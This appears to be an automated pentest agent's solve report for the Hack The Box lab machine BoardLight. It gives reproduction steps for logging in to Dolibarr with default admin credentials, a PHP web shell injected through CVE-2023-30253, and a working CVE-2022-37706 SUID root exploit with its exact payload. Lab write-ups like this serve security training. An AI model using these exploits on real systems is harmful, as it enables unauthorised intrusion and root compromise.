# BoardLight (HTB machine 603)

- **Difficulty** 32 (Easy), Linux
- **Started** 2026-11-26T09:39:04Z, IP `10.129.231.37`
- **ArTeX task** 21
- **User flag** `4ee88e423da40aff49b70d4ab9b606e0` — accepted
- **Root flag** `1dce3066b4d5186d79c7af5626b3d7c6` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.231.37`.
- ArTeX task `21`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Dolibarr 17.0.0 Website module PHP code injection (CVE-2023-30253) leading to RCE as www-data (finding #35, `CWE-94 Code Injection / RCE`)
  - **high** — CVE-2022-37706 Enlightenment enlightenment_sys SUID root command injection (finding #36, `CWE-269 Privilege Escalation / SUID command injection`)
  - **medium** — Dolibarr 17.0.0 default administrative credentials admin:admin on crm.board.htb (finding #37, `CWE-1392 Default Credentials`)

## Evidence-backed expansion

### Enumeration

- Host: boardlight / 10.129.231.37, crm.board.htb (port 80, Apache/2.4.41 Ubuntu) (finding #35)
- Application: Dolibarr 17.0.0 (<meta name="generator" content="Dolibarr 17.0.0">) (finding #35)
- Vulnerable module: Website (/website/index.php, actions editsource / updatesource, addcontainer) (finding #35)
- Storage sink: /var/www/html/crm.board.htb/documents/website/<site>/<page>.tpl.php (finding #35)
- Execution endpoint: /public/website/index.php?website=<site>&pageref=<page> (GET, no auth) (finding #35)
- Parameters: PAGE_CONTENT (page source), website, pageid, WEBSITE_PAGENAME, cmd (attacker-supplied) (finding #35)
- Credential exposure: /var/www/html/crm.board.htb/htdocs/conf/conf.php (finding #35)
- Asset: boardlight / 10.129.231.37 (Linux), SSH/22, HTTP/80. (finding #36)
- Package: enlightenment + enlightenment-data 0.23.1-4 (dpkg -l, step 10606); binary dated 2020-01-29. (finding #36)
- Vulnerable interface: /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys (-rwsr-xr-x root root 26944), invoked as enlightenment_sys /bin/mount -o <opts> <source> <target>. (finding #36)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #35 (critical, `CWE-94 Code Injection / RCE`) — Dolibarr 17.0.0 Website module PHP code injection (CVE-2023-30253) leading to RCE as www-data**
- **Attack path:** The Dolibarr 17.0.0 instance at http://crm.board.htb (10.129.231.37) stores the "Website" module page source verbatim into a file named <page>.tpl.php under the web-served documents/website/<site>/ directory. An authenticated administrator can therefore place raw <?PHP ... ?> code in a page, and any subsequent request to the public page /public/website/index.php?website=<ref>&pageref=<page> executes it as the Apache user www-data.
- **Reproduction / commands:** (1) Log in and keep the session cookie. GET http://crm.board.htb/ → extract name="token" value="<TOK>". POST http://crm.board.htb/ with body token=<TOK>&username=admin&password=<redacted> → 302 Location: /admin/index.php?mainmenu=home&leftmenu=setup&mesg=setupnotcomplete … (2) Create a website container (only if one does not exist). GET /website/index.php?action=createsite and post action=addsite&WEBSITE_REF=s1 → site s1. (3) Create a page inside the site. → redirect to the page editor; the created container is pageid=1. (4) Open the source editor to obtain its CSRF token, then save the payload. GET /website/index.php?website=s1&pageid=1&action=editsource&token=<TOK> → parse <input type="hidden" name="token" value="<TOK2>">. POST /website/index.php (form-encoded) with …

**Finding #36 (high, `CWE-269 Privilege Escalation / SUID command injection`) — CVE-2022-37706 Enlightenment enlightenment_sys SUID root command injection**
- **Attack path:** The setuid-root helper /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys shipped with Enlightenment 0.23.1-4 on HTB host boardlight (10.129.231.37) builds a /bin/mount command line from a caller-controlled mount source path and hands it to a shell without escaping. A ; inside the path therefore terminates the intended command and runs attacker-supplied code as root — classic CVE-2022-37706. On this host it was used to copy /root/root.txt out and to prove uid=0(root).
- **Reproduction / commands:** (1) Confirm the vulnerable binary and version: ls -l /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys dpkg -l | grep -i enlight (2) Plant the payload script (anything you want run as root): cat > /tmp/exploit <<'SH' #!/bin/sh id > /tmp/root_id.txt chmod a+x /tmp/exploit mkdir -p "/dev/../tmp/;/tmp/exploit" (3) Trigger the injection — note the trailing comma after uid=$(id -u) and the ; inside the quoted source argument: /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys /bin/mount \ "/dev/../tmp/;/tmp/exploit" /tmp///net; echo "rc=$?" (4) Read the root-produced artifacts: cat /tmp/root_pwn.txt; cat /tmp/root_id.txt Observed: <hex omitted> and uid=0(root) gid=0(root) groups=0(root),4(adm),1000(larissa). For an interactive root shell, substitute step 2 with echo /bin/sh > /tmp/exploit (the upstream public …

**Finding #37 (medium, `CWE-1392 Default Credentials`) — Dolibarr 17.0.0 default administrative credentials admin:admin on crm.board.htb**
- **Attack path:** The Dolibarr 17.0.0 CRM exposed at crm.board.htb (10.129.231.37:80) ships with — and still accepts — the installer default administrative credentials admin:<redacted> A single unauthenticated POST to the login form authenticates the attacker as the application administrator, which in this deployment was the entry point for enabling the Website module and injecting PHP, giving code execution as www-data and ultimately root on the host.
- **Reproduction / commands:** (1) Resolve the vhost and fetch the login page to obtain a CSRF token: <redacted> -sS --noproxy '*' -c cj.txt -b cj.txt \ http://crm.board.htb/ -o login.html TOK=$(grep -o 'name="token" value="[^"]*"' login.html | sed 's/.*value="//;s/"//') (2) Submit the default credentials with that token: <redacted> -sS -i --noproxy '*' -c cj.txt -b cj.txt \ http://crm.board.htb/ (3) Confirm the authenticated session by requesting an admin page: curl -sS -o admin.html -w '%{http_code}\n' --noproxy '*' -b cj.txt \ 'http://crm.board.htb/admin/index.php?mainmenu=home' grep -c Logout admin.html Expected: 302 to …

### Privilege escalation

- **Finding #35 (critical) — Dolibarr 17.0.0 Website module PHP code injection (CVE-2023-30253) leading to RCE as www-data:** The Dolibarr 17.0.0 instance at http://crm.board.htb (10.129.231.37) stores the "Website" module page source verbatim into a file named <page>.tpl.php under the web-served documents/website/<site>/ directory. An authenticated administrator can therefore place raw <?PHP ... ?> code in a page, and any subsequent request to the public page /public/website/index.php?website=<ref>&pageref=<page> executes it as the Apache user www-data.
- **Finding #36 (high) — CVE-2022-37706 Enlightenment enlightenment_sys SUID root command injection:** The setuid-root helper /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys shipped with Enlightenment 0.23.1-4 on HTB host boardlight (10.129.231.37) builds a /bin/mount command line from a caller-controlled mount source path and hands it to a shell without escaping. A ; inside the path therefore terminates the intended command and runs attacker-supplied code as root — classic CVE-2022-37706. On this host it was used to copy /root/root.txt out and to prove …
- **Finding #37 (medium) — Dolibarr 17.0.0 default administrative credentials admin:admin on crm.board.htb:** The Dolibarr 17.0.0 CRM exposed at crm.board.htb (10.129.231.37:80) ships with — and still accepts — the installer default administrative credentials admin:<redacted> A single unauthenticated POST to the login form authenticates the attacker as the application administrator, which in this deployment was the entry point for enabling the Website module and injecting PHP, giving code execution as www-data and ultimately root on the host.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 603).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=21` has status `done`, completed `2026-11-26T09:45:22.514147+00:00`.
- Findings recorded for this task: 3 (finding IDs #35, #36, #37).
- Measured impact recorded in finding reports: #35: 1 of 1 payload form executed: a single injected <?PHP echo "PWN:"; system($_GET["cmd"]); ?> page rendered and executed on the first request to the public URL; no encoding/filter bypass variants were needed. Command output returned in-band: PWN:uid=33(www-data) gid=33(www-data) … | #36: 1 of 2 payload variants achieved the objective: the variant without the trailing comma after uid=$(id -u) returned rc=40 and executed nothing (step 10622); adding the comma produced rc=0 and root-owned output files (step 10630). Both variants are recorded; the difference …

### Source references

- Queue entry: `notes/queue.json` (id 603, slug `boardlight-603`, state `solved`, retired `true`).
- Task record: `data/tasks/21/` (17 files; task name `HTB BoardLight (10.129.231.37)`).
- Local ARTEX task DB findings: #35, #36, #37.
- Captured transcripts: `data/transcripts/conv-36.jsonl`, `data/transcripts/conv-37.jsonl`, `data/transcripts/conv-38.jsonl`, `data/transcripts/exp21-planner.jsonl`, `data/transcripts/exp21-worker-i282.jsonl`, `data/transcripts/exp21-worker-i292.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.231.37`.
- Historical ARTEX run log: `.work/logs/box-603.log` (main checkout).
